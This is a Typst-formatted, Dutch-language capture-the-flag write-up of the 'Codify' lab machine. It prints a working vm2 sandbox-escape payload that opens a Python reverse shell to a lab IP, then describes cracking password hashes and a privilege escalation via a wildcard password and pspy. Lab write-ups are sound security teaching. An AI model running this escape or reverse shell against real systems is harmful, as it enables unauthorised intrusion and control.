#import "/template.typ": article

#document(
  "/writeups/codify.html",
  title: "Codify",
  date: datetime(year: 2023, month: 11, day: 5),
  keywords: ("linux", "easy"),
)[
  #show: article

  Kijkend naar de website lijkt dit om een tool te gaan voor het draaien van
  NodeJS code in een _Secure Environment_. In de `/about` pagina is te zien dat
  deze _Secure Environment_ gaat om `vm2@3.9.16`. Snelle google later en ik vind
  een sandbox bypass, #link(
    "https://security.snyk.io/vuln/SNYK-JS-VM2-5537100",
  )[linkje].

  Met de volgende payload een revshell te pakken:

  ```js
  const { VM } = require("vm2");
  const vm = new VM();

  // Python
  const payload = `python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("10.10.14.82",9001)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); import pty; pty.spawn("bash")'`

  const code = `
    const err = new Error();
    err.name = {
      toString: new Proxy(() => "", {
        apply(target, thiz, args) {
          const process = args.constructor.constructor("return process")();
          throw process.mainModule.require("child_process").execSync(\`${payload}\`).toString();
        },
      }),
    };
    try {
      err.stack;
    } catch (stdout) {
      stdout;
    }
  `;

  console.log(vm.run(code));
  ```

  = Foothold

  Rondkijkend in de verschillende folders vind ik in `/var/www` een SQLite
  database. Hierin staan ook password hashes en met hashcat vind ik de volgende
  credentials:

  ```
  joshua:spongebob1
  ```

  Deze credentials testen en hiermee ook SSH toegang.

  = PrivEsc

  Joshua mag een database backup script draaien maar hiervoor zijn wel
  credentials nodig. Nu is dit wel te bypassen door als wachtwoord `*` mee te
  geven.

  Hierna draait het backup script `mysqldump -u root -p "<PASSWORD>"`, om te
  achterhalen wat er precies meegegeven wordt als `<PASSWORD>` waarde `pspy`
  geüpload. In `pspy` is de volledige cmdline dan te zien en dus ook de waarde
  van `<PASSWORD>`.

  Het wachtwoord dat hier terug komt werkt niet alleen voor MySQL maar ook voor
  de root user.
]
